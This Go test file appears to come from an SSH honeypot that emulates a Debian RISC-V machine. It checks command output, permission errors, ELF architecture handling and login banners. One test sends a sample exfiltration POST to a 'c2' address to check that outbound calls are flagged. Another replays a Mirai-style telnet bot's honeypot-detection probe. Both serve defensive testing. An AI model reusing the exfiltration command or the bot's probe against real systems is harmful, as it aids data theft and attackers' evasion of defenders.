package debianriscv

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"io"
	"io/fs"
	"os"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/linuxcmd"
	"github.com/tstromberg/confuSSHion/pkg/mount"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func newTestEnv(t *testing.T) *Env {
	t.Helper()
	e, err := New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root", Size: 4096},
	}, Config{Hostname: "rv64-test"})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	return e
}

func runShell(t *testing.T, e *Env, user, cmd string) (stdout, stderr string, exit int) {
	t.Helper()
	usr, _ := e.LookupPersonaUser(user)
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}
	sh := shell.New(fsys, 1200, usr.Home, e.InitialEnv(usr.Name))
	var outBuf, errBuf bytes.Buffer
	sh.Stdin = strings.NewReader("")
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	sh.Cmds = e.Commands()
	code := sh.RunCommand(t.Context(), cmd)
	return outBuf.String(), errBuf.String(), code
}

func TestDebianRISCVPersonaAndCommands(t *testing.T) {
	e := newTestEnv(t)

	tests := []struct {
		name    string
		user    string
		cmd     string
		wantOut string
		wantErr string
		code    int
	}{
		{"uname -a", "root", "uname -a", "Linux rv64-test 6.12.27-riscv64 #1 SMP Debian 6.12.27-1 (2025-05-06) riscv64 GNU/Linux", "", 0},
		{"arch", "root", "arch", "riscv64\n", "", 0},
		{"nproc", "root", "nproc", "4\n", "", 0},
		{"lscpu", "root", "lscpu", "SiFive U74-MC", "", 0},
		{"lsblk", "root", "lsblk", "mmcblk0p2", "", 0},
		{"free -h", "root", "free -h", "7.7Gi", "", 0},
		{"cpuinfo", "root", "cat /proc/cpuinfo", "rv64imafdc", "", 0},
		{"dt model", "root", "cat /proc/device-tree/model", "StarFive VisionFive 2", "", 0},
		{"os-release", "root", "cat /etc/os-release", "Debian GNU/Linux 13 (trixie)", "", 0},
		{"ip addr", "root", "ip a", "10.24.6.18/24", "", 0},
		{"ss", "root", "ss -tulpn", "sshd", "", 0},
		{"ps aux", "root", "ps aux", "/sbin/init", "", 0},
		{"systemctl", "root", "systemctl status ssh", "OpenBSD Secure Shell server", "", 0},
		{"dpkg arch", "root", "dpkg --print-architecture", "riscv64\n", "", 0},
		{"dpkg list", "root", "dpkg -l", "base-files", "", 0},
		{"dmesg root", "root", "dmesg", "OpenSBI v1.5", "", 0},
		{"dmesg nonroot", "ops", "dmesg", "", "Operation not permitted", 1},
		{"file bash", "root", "file /usr/bin/bash", "UCB RISC-V", "", 0},
		{"apt update root", "root", "apt update", "trixie InRelease", "", 0},
		{"apt update nonroot", "ops", "apt update", "", "Permission denied", 100},
		{"ping loopback", "root", "ping -c 1 127.0.0.1", "PING 127.0.0.1", "", 0},
		{"perl version", "root", "perl -v", "This is perl 5, version 5.40.1", "", 0},
		{"perl print", "root", `perl -e 'print "ok\n"'`, "ok\n", "", 0},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			out, errOut, code := runShell(t, e, tc.user, tc.cmd)
			if code != tc.code {
				t.Errorf("exit = %d, want %d (stdout=%q stderr=%q)", code, tc.code, out, errOut)
			}
			if tc.wantOut != "" && !strings.Contains(out, tc.wantOut) {
				t.Errorf("stdout = %q, want substring %q", out, tc.wantOut)
			}
			if tc.wantErr != "" && !strings.Contains(errOut, tc.wantErr) {
				t.Errorf("stderr = %q, want substring %q", errOut, tc.wantErr)
			}
		})
	}
}

func TestAcceptsELF(t *testing.T) {
	e := newTestEnv(t)

	rv64 := make([]byte, 32)
	copy(rv64, "\x7fELF\x02\x01\x01")
	rv64[18] = 243 // EM_RISCV (little-endian)
	if msg := e.CheckELF(rv64, "./bot"); msg != "" {
		t.Errorf("CheckELF(riscv64) = %q, want empty", msg)
	}

	x86 := make([]byte, 32)
	copy(x86, "\x7fELF\x02\x01\x01")
	x86[18] = 62 // EM_X86_64
	if msg := e.CheckELF(x86, "./bot"); !strings.Contains(msg, "Exec format error") {
		t.Errorf("CheckELF(x86_64) = %q, want Exec format error", msg)
	}

	rv32 := make([]byte, 32)
	copy(rv32, "\x7fELF\x01\x01\x01")
	rv32[18] = 243 // 32-bit RISC-V
	if msg := e.CheckELF(rv32, "./bot"); msg == "" {
		t.Error("CheckELF(riscv32) = empty, want error")
	}
}

func TestGNUTarAndOutboundPostBlock(t *testing.T) {
	e := newTestEnv(t)
	var blocked []string
	e.OnOutbound = func(tool string, _ []string) {
		blocked = append(blocked, tool)
	}

	usr, _ := e.LookupPersonaUser("root")
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}

	// Write a gzipped tar archive into /tmp/pkg.tgz and extract with GNU flags.
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	payload := []byte("hello from riscv gnu tar\n")
	if err := tw.WriteHeader(&tar.Header{Name: "sub/msg.txt", Mode: 0o644, Size: int64(len(payload)), Typeflag: tar.TypeReg}); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(payload); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	if err := fsys.WriteFile("/tmp/pkg.tgz", buf.Bytes(), 0o644, false); err != nil {
		t.Fatal(err)
	}

	sh := shell.New(fsys, 1200, "/tmp", e.InitialEnv("root"))
	var outBuf, errBuf bytes.Buffer
	sh.Stdin = strings.NewReader("")
	sh.Stdout = &outBuf
	sh.Stderr = &errBuf
	sh.Cmds = e.Commands()
	if code := sh.RunCommand(t.Context(), "tar --extract --gzip --file=/tmp/pkg.tgz -C /tmp && cat /tmp/sub/msg.txt"); code != 0 {
		t.Fatalf("tar extract failed code=%d stderr=%q", code, errBuf.String())
	}
	if !strings.Contains(outBuf.String(), "hello from riscv gnu tar") {
		t.Errorf("extracted output = %q", outBuf.String())
	}

	if code := sh.RunCommand(t.Context(), "curl -s -X POST -d 'exfil=1' http://198.51.100.1/c2"); code != 0 {
		t.Errorf("curl POST exit = %d, want 0", code)
	}
	if len(blocked) != 1 || blocked[0] != "curl-post" {
		t.Errorf("blocked outbound = %v, want [curl-post]", blocked)
	}
}

func TestRealDebianRISCVBaseImage(t *testing.T) {
	mountsPath := os.Getenv("CONFUSSHION_DEBIAN_RISCV_BASE")
	if mountsPath == "" {
		t.Skip("set CONFUSSHION_DEBIAN_RISCV_BASE to test against real Debian 13 riscv64 base.mounts")
	}
	tree, err := mount.Load(mountsPath)
	if err != nil {
		t.Fatalf("mount.Load(%s): %v", mountsPath, err)
	}
	defer tree.Close() //nolint:errcheck // test cleanup

	e, err := New(tree.Nodes, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	out, _, code := runShell(t, e, "root", "dpkg -l | grep bash && file /usr/bin/bash && cat /etc/debian_version")
	if code != 0 || !strings.Contains(out, "bash") || !strings.Contains(out, "UCB RISC-V") {
		t.Fatalf("real image check code=%d out=%q", code, out)
	}
}

func TestDebianRISCVStorageAndDeviceConsistency(t *testing.T) {
	e := newTestEnv(t)
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}

	for _, p := range []string{
		"/proc/partitions", "/swapfile",
		"/dev/disk/by-uuid/41e9a812-30f1-4c2b-9d1a-61e04b8c12a0",
		"/dev/disk/by-uuid/8f3c91a4-7b2e-4d1c-9e42-3a6b5f81d204",
		"/dev/disk/by-uuid/c21b09e2-4a91-428d-8e5c-9410a28f0b17",
		"/sys/block/mmcblk0/size", "/sys/block/mmcblk0/rotational", "/sys/block/mmcblk0/device/model",
		"/sys/block/nvme0n1/size", "/sys/block/nvme0n1/rotational", "/sys/block/nvme0n1/device/model",
	} {
		if _, err := fsys.Lstat(p); err != nil {
			t.Errorf("missing expected path %s: %v", p, err)
		}
	}

	// df bugs fixed: df -T uses 1K-blocks, df -m uses 1M-blocks, df -h / /srv/build filters and uses GNU ceiling Use%.
	out, errOut, code := runShell(t, e, "root", "df -T")
	if code != 0 || errOut != "" || !strings.Contains(out, "1K-blocks") {
		t.Errorf("df -T => code=%d stderr=%q stdout=%q", code, errOut, out)
	}
	out, errOut, code = runShell(t, e, "root", "df -m")
	if code != 0 || errOut != "" || !strings.Contains(out, "1M-blocks") {
		t.Errorf("df -m => code=%d stderr=%q stdout=%q", code, errOut, out)
	}
	out, errOut, code = runShell(t, e, "root", "df -h / /srv/build")
	if code != 0 || errOut != "" || !strings.Contains(out, "/dev/mmcblk0p2") || !strings.Contains(out, "/dev/nvme0n1p1") ||
		!strings.Contains(out, "26%") || !strings.Contains(out, "161G") || strings.Contains(out, "/boot") {
		t.Errorf("df -h / /srv/build => code=%d stderr=%q stdout=%q", code, errOut, out)
	}

	// Cross-command consistency across fstab, lsblk -f, blkid, fdisk -l, /proc/partitions, findmnt, swapon, lsusb.
	fstabRaw, err := fsys.ReadFile("/etc/fstab")
	if err != nil {
		t.Fatalf("ReadFile(/etc/fstab): %v", err)
	}
	uuids := []string{
		"41e9a812-30f1-4c2b-9d1a-61e04b8c12a0",
		"8f3c91a4-7b2e-4d1c-9e42-3a6b5f81d204",
		"c21b09e2-4a91-428d-8e5c-9410a28f0b17",
	}
	for _, u := range uuids {
		if !strings.Contains(string(fstabRaw), u) {
			t.Errorf("/etc/fstab missing UUID %s", u)
		}
	}

	for _, tc := range []struct {
		cmd   string
		wants []string
	}{
		{"lsblk -f", uuids},
		{"lsblk -p -d", []string{"/dev/mmcblk0", "/dev/nvme0n1"}},
		{"lsblk -b", []string{"62537072640", "256060514304"}},
		{"blkid", uuids},
		{"fdisk -l", []string{"/dev/mmcblk0: 58.24 GiB", "122142720 sectors", "/dev/nvme0n1: 238.47 GiB", "500118192 sectors"}},
		{"findmnt", []string{"TARGET", "/boot", "/srv/build"}},
		{"swapon --show", []string{"/swapfile", "file"}},
		{"lsusb", []string{"VIA Labs, Inc. Hub"}},
	} {
		out, errOut, code = runShell(t, e, "root", tc.cmd)
		if code != 0 || errOut != "" {
			t.Errorf("%q => code=%d stderr=%q stdout=%q", tc.cmd, code, errOut, out)
		}
		for _, want := range tc.wants {
			if !strings.Contains(out, want) {
				t.Errorf("%q missing %q in:\n%s", tc.cmd, want, out)
			}
		}
	}

	// Non-root fdisk -l must fail with Permission denied.
	_, errOut, code = runShell(t, e, "ops", "/usr/sbin/fdisk -l")
	if code != 1 || !strings.Contains(errOut, "Permission denied") {
		t.Errorf("non-root fdisk -l => code=%d stderr=%q", code, errOut)
	}
}

func TestDebianRISCVMOTDAndDynamicUser(t *testing.T) {
	e, err := New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root", Size: 4096},
	}, Config{Hostname: "rv64-lab", IPv4: "10.77.3.25"})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "claude", Group: "claude"}

	// /etc/motd contains ONLY the stock Debian disclaimer (no uname line, no Last login).
	motdRaw, err := fsys.ReadFile("/etc/motd")
	if err != nil {
		t.Fatalf("ReadFile(/etc/motd): %v", err)
	}
	if string(motdRaw) != stockDebianMOTD {
		t.Errorf("/etc/motd = %q, want %q", string(motdRaw), stockDebianMOTD)
	}
	if strings.Contains(string(motdRaw), "Linux rv64-lab") || strings.Contains(string(motdRaw), "Last login:") {
		t.Errorf("/etc/motd must not contain uname or Last login:\n%s", string(motdRaw))
	}

	// /etc/update-motd.d/10-uname is seeded with 0o755.
	st, err := fsys.Stat("/etc/update-motd.d/10-uname")
	if err != nil {
		t.Fatalf("Stat(/etc/update-motd.d/10-uname): %v", err)
	}
	if st.Mode.Perm() != 0o755 {
		t.Errorf("/etc/update-motd.d/10-uname mode = %o, want 0755", st.Mode.Perm())
	}
	scriptRaw, err := fsys.ReadFile("/etc/update-motd.d/10-uname")
	if err != nil || string(scriptRaw) != "#!/bin/sh\nuname -snrvm\n" {
		t.Errorf("/etc/update-motd.d/10-uname = (%q, %v), want uname script", string(scriptRaw), err)
	}

	// LoginBanner composes uname + stock /etc/motd + dynamic Last login with SubnetJumpIP.
	t1 := time.Date(2026, 7, 10, 14, 30, 0, 0, time.UTC)
	t2 := time.Date(2026, 9, 15, 8, 15, 0, 0, time.UTC)
	b1 := e.LoginBanner(t1)
	b2 := e.LoginBanner(t2)
	if b1 == b2 {
		t.Errorf("LoginBanner did not update timestamps")
	}
	wantPrefix := "Linux rv64-lab 6.12.27-riscv64 #1 SMP Debian 6.12.27-1 (2025-05-06) riscv64\n" + stockDebianMOTD
	if b1 != wantPrefix+"Last login: Thu Jul  9 11:30:00 2026 from 10.77.3.2\n" {
		t.Errorf("LoginBanner(t1) = %q", b1)
	}
	if b2 != wantPrefix+"Last login: Mon Sep 14 05:15:00 2026 from 10.77.3.2\n" {
		t.Errorf("LoginBanner(t2) = %q", b2)
	}

	// Prompt and dynamic user propagation across ps, top, w, who, last, id.
	if got := e.Prompt("claude", "/home/claude"); got != "claude@rv64-lab:~$ " {
		t.Errorf("Prompt(claude, /home/claude) = %q, want %q", got, "claude@rv64-lab:~$ ")
	}
	for _, tc := range []struct {
		cmd   string
		wants []string
	}{
		{"ps aux", []string{"claude", "ps aux"}},
		{"top -b -n 1", []string{"claude"}},
		{"last", []string{"claude", "10.77.3.2"}},
		{"id", []string{"uid=1050(claude)", "gid=1050(claude)"}},
	} {
		out, errOut, code := runShell(t, e, "claude", tc.cmd)
		if code != 0 || errOut != "" {
			t.Errorf("%q as claude => code=%d stderr=%q stdout=%q", tc.cmd, code, errOut, out)
		}
		for _, want := range tc.wants {
			if !strings.Contains(out, want) {
				t.Errorf("%q as claude missing %q:\n%s", tc.cmd, want, out)
			}
		}
	}

	// utmp records only pty sessions: w and who see an interactive login,
	// not a non-interactive exec.
	if out, _, code := runShell(t, e, "claude", "who"); code != 0 || out != "" {
		t.Errorf("non-interactive who => code=%d stdout=%q, want empty", code, out)
	}
	for _, cmd := range []string{"w", "who"} {
		sh := shell.New(fsys, 1200, "/home/claude", e.InitialEnv("claude"))
		var outBuf, errBuf bytes.Buffer
		sh.Stdout = &outBuf
		sh.Stderr = &errBuf
		sh.Cmds = e.Commands()
		sh.TTY = nopTTY{}
		sh.Run(t.Context(), cmd)
		if stdout, stderr := outBuf.String(), errBuf.String(); sh.Status != 0 || stderr != "" ||
			!strings.Contains(stdout, "claude") || !strings.Contains(stdout, "10.77.3.2") {
			t.Errorf("interactive %s => code=%d stderr=%q stdout=%q", cmd, sh.Status, stderr, stdout)
		}
	}

	// Non-TTY bare top must fail with procps-ng's "top: failed tty get".
	out, errOut, code := runShell(t, e, "claude", "top")
	if code != 1 || !strings.Contains(errOut, "top: failed tty get") || out != "" {
		t.Errorf("non-TTY top => code=%d out=%q err=%q, want code=1 failed tty get", code, out, errOut)
	}

	// Piped lscpu omits tree indentation (matching util-linux lscpu).
	out, errOut, code = runShell(t, e, "claude", "lscpu | grep 'Model name'")
	if code != 0 || errOut != "" || !strings.HasPrefix(out, "Model name:") {
		t.Errorf("piped lscpu | grep Model name => code=%d out=%q err=%q, want unindented Model name:", code, out, errOut)
	}
}

// nopTTY is an interactive terminal with no input.
type nopTTY struct{}

func (nopTTY) ReadLine() (string, error)           { return "", io.EOF }
func (nopTTY) ReadPassword(string) (string, error) { return "", io.EOF }
func (nopTTY) SetPrompt(string)                    {}

// lineTTY is an interactive terminal that reads its lines from a script.
type lineTTY struct{ lines []string }

func (t *lineTTY) ReadLine() (string, error) {
	if len(t.lines) == 0 {
		return "", io.EOF
	}
	line := t.lines[0]
	t.lines = t.lines[1:]
	return line, nil
}
func (*lineTTY) ReadPassword(string) (string, error) { return "", io.EOF }
func (*lineTTY) SetPrompt(string)                    {}

// TestTelnetBotShellProbe replays a Mirai-style telnet bot's honeypot check:
// it escapes a router CLI with enable/shell/sh, lands in dash (whose echo has
// no -e, -n flags or \x escapes), and looks for HELLOWORLD. Expected output
// is from bash 5 and dash on a real Debian system.
func TestTelnetBotShellProbe(t *testing.T) {
	e := newTestEnv(t)
	usr, _ := e.LookupPersonaUser("root")
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}
	sh := shell.New(fsys, 1200, usr.Home, e.InitialEnv(usr.Name))
	sh.Cmds = e.Commands()
	var out bytes.Buffer
	sh.Stdin, sh.Stdout, sh.Stderr = strings.NewReader(""), &out, &out
	sh.TTY = &lineTTY{lines: []string{
		"ping;sh", "shell", "sh", "enable", "ping;sh", "shell", "sh",
		`echo -en "\x48\x45\x4c\x4c\x4f\x57\x4f\x52\x4c\x44"`,
	}}
	sh.RunInteractive(t.Context(), nil, func(*shell.Shell) string { return "" })

	want := "ping: usage error: Destination address required\n" +
		"sh: 1: shell: not found\n" +
		"sh: 1: enable: not found\n" +
		"ping: usage error: Destination address required\n" +
		"sh: 1: shell: not found\n" +
		`-en \x48\x45\x4c\x4c\x4f\x57\x4f\x52\x4c\x44` + "\n"
	if got := out.String(); !strings.HasPrefix(got, want) {
		t.Errorf("probe transcript =\n%s\nwant prefix\n%s", got, want)
	}
}

// TestSysVLs checks the SVR4 ls flavor: fixed columns, and errors that name
// only the file.
func TestSysVLs(t *testing.T) {
	e := newTestEnv(t)
	cmds := e.Commands()
	cmds["/bin/ls"], cmds["/usr/bin/ls"] = linuxcmd.CmdSysVLs, linuxcmd.CmdSysVLs
	usr, _ := e.LookupPersonaUser("root")
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: usr.Name, Group: usr.Group}
	if err := fsys.WriteFile("/x", []byte("hello"), 0o644, false); err != nil {
		t.Fatal(err)
	}
	sh := shell.New(fsys, 1200, usr.Home, e.InitialEnv(usr.Name))
	var out, errOut bytes.Buffer
	sh.Stdin, sh.Stdout, sh.Stderr, sh.Cmds = strings.NewReader(""), &out, &errOut, cmds
	if code := sh.RunCommand(t.Context(), "/bin/ls -l /x"); code != 0 ||
		!regexp.MustCompile(`^-rw-r--r--   1 root     root            5 \w{3} [ \d]\d \d\d:\d\d /x\n$`).MatchString(out.String()) {
		t.Errorf("ls -l /x = %d %q", code, out.String())
	}
	if code := sh.RunCommand(t.Context(), "/bin/ls /nonexist"); code != 2 || errOut.String() != "/nonexist: No such file or directory\n" {
		t.Errorf("ls /nonexist = %d %q", code, errOut.String())
	}
}
